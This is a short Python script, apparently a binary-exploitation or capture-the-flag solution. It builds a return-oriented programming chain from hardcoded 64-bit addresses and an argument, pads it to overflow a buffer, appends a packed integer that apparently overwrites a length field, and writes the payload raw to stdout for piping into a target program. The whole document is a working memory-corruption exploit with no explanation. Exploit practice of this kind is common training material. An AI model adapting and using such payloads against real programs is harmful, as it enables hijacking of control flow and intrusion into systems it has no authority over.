import struct
import sys


def p64(x):
    return struct.pack("<Q", x)


chain = p64(0x4018A4) + p64(0x4018A3) + p64(4) + p64(0x401677)

payload = chain + b"B" * (128 - len(chain)) + b"C" * 128 + struct.pack("<i", 168)

sys.stdout.buffer.write(payload)
